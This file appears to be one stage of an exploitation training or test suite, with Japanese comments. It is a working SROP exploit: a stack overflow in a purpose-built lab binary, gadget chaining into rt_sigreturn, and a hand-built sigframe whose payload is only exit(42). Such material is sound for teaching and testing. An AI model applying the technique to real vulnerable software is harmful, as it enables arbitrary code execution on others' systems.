"""x64 の SROP 段階（qemu-user 越し）。

題材は `hello_srop`（`read(0, buf, 2048)`、buf は 256 バイト、NX 有効・No PIE・
カナリア無し）。264 バイトで戻り先を書き換えられる。

やることは 3 つ。

1. `pop rax ; ret` で rax に 15（`rt_sigreturn`）を入れ、`syscall ; ret` を叩く
   （ガジェットは題材が No PIE なので **バイナリ内の固定アドレス**を使う。libc から
   `syscall ; ret` / `pop rax ; ret` を探すやり方は libc のビルド次第で見つからず、
   実際に CI の ubuntu-26.04 の libc では `pop rax ; ret` が無くて落ちた。libc の
   リークも要らないので、このほうが段階の主張にも合う）
2. `syscall` の直後に sigframe を置く。`rt_sigreturn` は **rsp-8** をフレーム先頭と
   みなすので、`syscall` ガジェットの 8 バイトのスロット自体がフレームの先頭
   （pretcode 枠）になる。ここが 8 バイトずれると qemu は別の場所を読む
3. フレームで `rip` / `rax` / `rdi` を復元し、`exit(42)` を実行させる

**cs / ss は必ず入れる**（0x33 / 0x2b）。pwntools の `SigreturnFrame` はここを 0 の
ままにするので、自分でバイトを置く。0 のままだと qemu-user 10.2.1 は不正セレクタで
#GP を上げ、そのまま longjmp して

    ERROR:accel/tcg/cpu-exec.c:515:cpu_exec_longjmp_cleanup:
      assertion failed: (cpu == current_cpu)

で本体ごと落ちる（パッチを当てたビルドではゲストに SIGSEGV が返る）。

成功の判定は終了コード 42。`exit(42)` が走ったこと自体が、フレームで全レジスタを
復元できた証拠になる。
"""
from .common import *

from . import marker as stage_marker




# x86_64 Linux UAPI `rt_sigframe` / `sigcontext` オフセット（`sigframe_dump_x64.c` で実測照合。T158）
FRAME = 280          # rsp-8 がフレーム先頭 → syscall ガジェットのスロット = 280
MCONTEXT = 48        # frame 先頭(pretcode 8B + uc_flags 8B + uc_link 8B + stack_t 24B) から uc_mcontext まで
RAX = MCONTEXT + 104
RDI = MCONTEXT + 64
RIP = MCONTEXT + 128
SEL = MCONTEXT + 144   # cs, gs, fs, ss（それぞれ uint16）
USER_CS = 0x33         # 64-bit user mode CS selector
USER_DS = 0x2B         # 64-bit user mode SS/DS selector
SYS_EXIT = 60


def build_frame(syscall, code=42):
    import struct
    f = bytearray(512)
    f[RAX:RAX + 8] = p64(SYS_EXIT)
    f[RDI:RDI + 8] = p64(code)      # 終了コード
    f[RIP:RIP + 8] = p64(syscall)   # exit の syscall へ戻す
    struct.pack_into("<HHHH", f, SEL, USER_CS, 0, 0, USER_DS)
    return bytes(f)


def find_gadgets(elf):
    """バイナリ内（No PIE）の固定ガジェット。gadgets.S が供給している。

    libc のバイト列を探す方式は libc のビルド次第で見つからない（実測: CI の
    ubuntu-26.04 の libc には `pop rax ; ret` が無い）。題材は No PIE なので、
    ここで固定アドレスを使えばリークも探索も要らない。
    """
    need = ("gadget_pop_rax", "gadget_syscall")
    missing = [n for n in need if n not in elf.symbols]
    if missing:
        print(f"題材にガジェットが無い: {missing}（gadgets.S をリンクしてビルドする）")
        return None, None
    pop_rax, syscall = elf.symbols["gadget_pop_rax"], elf.symbols["gadget_syscall"]
    print(f"pop rax: {pop_rax:#x} / syscall: {syscall:#x}（バイナリ内の固定アドレス）")
    return pop_rax, syscall


def main():
    elf = ELF(binary("hello_srop"), checksec=False)
    pop_rax, syscall = find_gadgets(elf)
    if pop_rax is None:
        return 1

    payload = flat_arch(
        b"A" * 264,
        p64(pop_rax), p64(15), p64(syscall),
        build_frame(syscall)[8:],                  # フレーム先頭 8 バイトは syscall の枠と重なる
    )
    # 題材は read(0, buf, 2048) なので、scanf("%s") と違って空白バイトの制約は無い

    _out, rc = send_and_collect(
        spawn("hello_srop", no_aslr=False), payload, timeout=5.0, decode=False, block=False, send_raw=True
    )

    if rc == 42:
        print(stage_marker(14))
        print(f"exit={rc}（sigframe で rax=60, rdi=42, rip=syscall を復元した）")
        return 0
    print(f"失敗: 終了コード {rc}")
    return 1


def run() -> bool:
    """段階を実行して成否を返す（T338）。"""
    return run_main(main)
